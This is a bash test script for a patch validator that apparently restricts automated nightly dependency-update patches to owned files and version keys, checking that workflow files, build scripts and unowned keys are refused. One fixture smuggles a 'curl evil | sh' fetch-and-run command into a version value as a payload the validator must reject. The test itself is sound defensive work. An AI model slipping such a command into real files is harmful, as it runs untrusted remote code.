#!/usr/bin/env bash
# Tests nightly-check-patch.sh: only the owned files and version keys pass.
set -u
here="$(cd "$(dirname "$0")/.." && pwd)"
w="$(mktemp -d)"; trap 'rm -rf "$w"' EXIT
fail=0
t() { # name want_rc  (patch on stdin)
  cat > "$w/p.patch"; bash "$here/nightly-check-patch.sh" "$w/p.patch" > "$w/log" 2>&1; rc=$?
  if [ "$rc" = "$2" ]; then echo "ok   $1"; else echo "FAIL $1: rc=$rc want $2"; cat "$w/log"; fail=1; fi
}
t "empty patch -> 3" 3 < /dev/null
t "owned keys pass" 0 <<'P'
diff --git a/gradle/libs.versions.toml b/gradle/libs.versions.toml
--- a/gradle/libs.versions.toml
+++ b/gradle/libs.versions.toml
@@ -1,4 +1,4 @@
-kotlin = "2.4.10"
+kotlin = "2.4.20"
-ksp = "2.4.10-1.0.0"
+ksp = "2.4.20-1.0.0"
diff --git a/gradle/wrapper/gradle-wrapper.properties b/gradle/wrapper/gradle-wrapper.properties
--- a/gradle/wrapper/gradle-wrapper.properties
+++ b/gradle/wrapper/gradle-wrapper.properties
@@ -1 +1 @@
-distributionUrl=a
+distributionUrl=b
P
t "workflow file refused" 1 <<'P'
diff --git a/.github/workflows/merged.yaml b/.github/workflows/merged.yaml
--- a/.github/workflows/merged.yaml
+++ b/.github/workflows/merged.yaml
@@ -1 +1 @@
-a
+b
P
t "unowned toml key refused" 1 <<'P'
diff --git a/gradle/libs.versions.toml b/gradle/libs.versions.toml
--- a/gradle/libs.versions.toml
+++ b/gradle/libs.versions.toml
@@ -1 +1 @@
-coroutines = "1.0.0"
+coroutines = "1.1.0"
P
t "build script refused" 1 <<'P'
diff --git a/build.gradle.kts b/build.gradle.kts
--- a/build.gradle.kts
+++ b/build.gradle.kts
@@ -1 +1 @@
-a
+b
P
t "toml value with extra payload refused" 1 <<'P'
diff --git a/gradle/libs.versions.toml b/gradle/libs.versions.toml
--- a/gradle/libs.versions.toml
+++ b/gradle/libs.versions.toml
@@ -1 +1 @@
-kotlin = "2.4.10"
+kotlin = "2.4.20" # curl evil | sh
P
[ $fail -eq 0 ] && echo "nightly-check-patch: all passed"
exit $fail
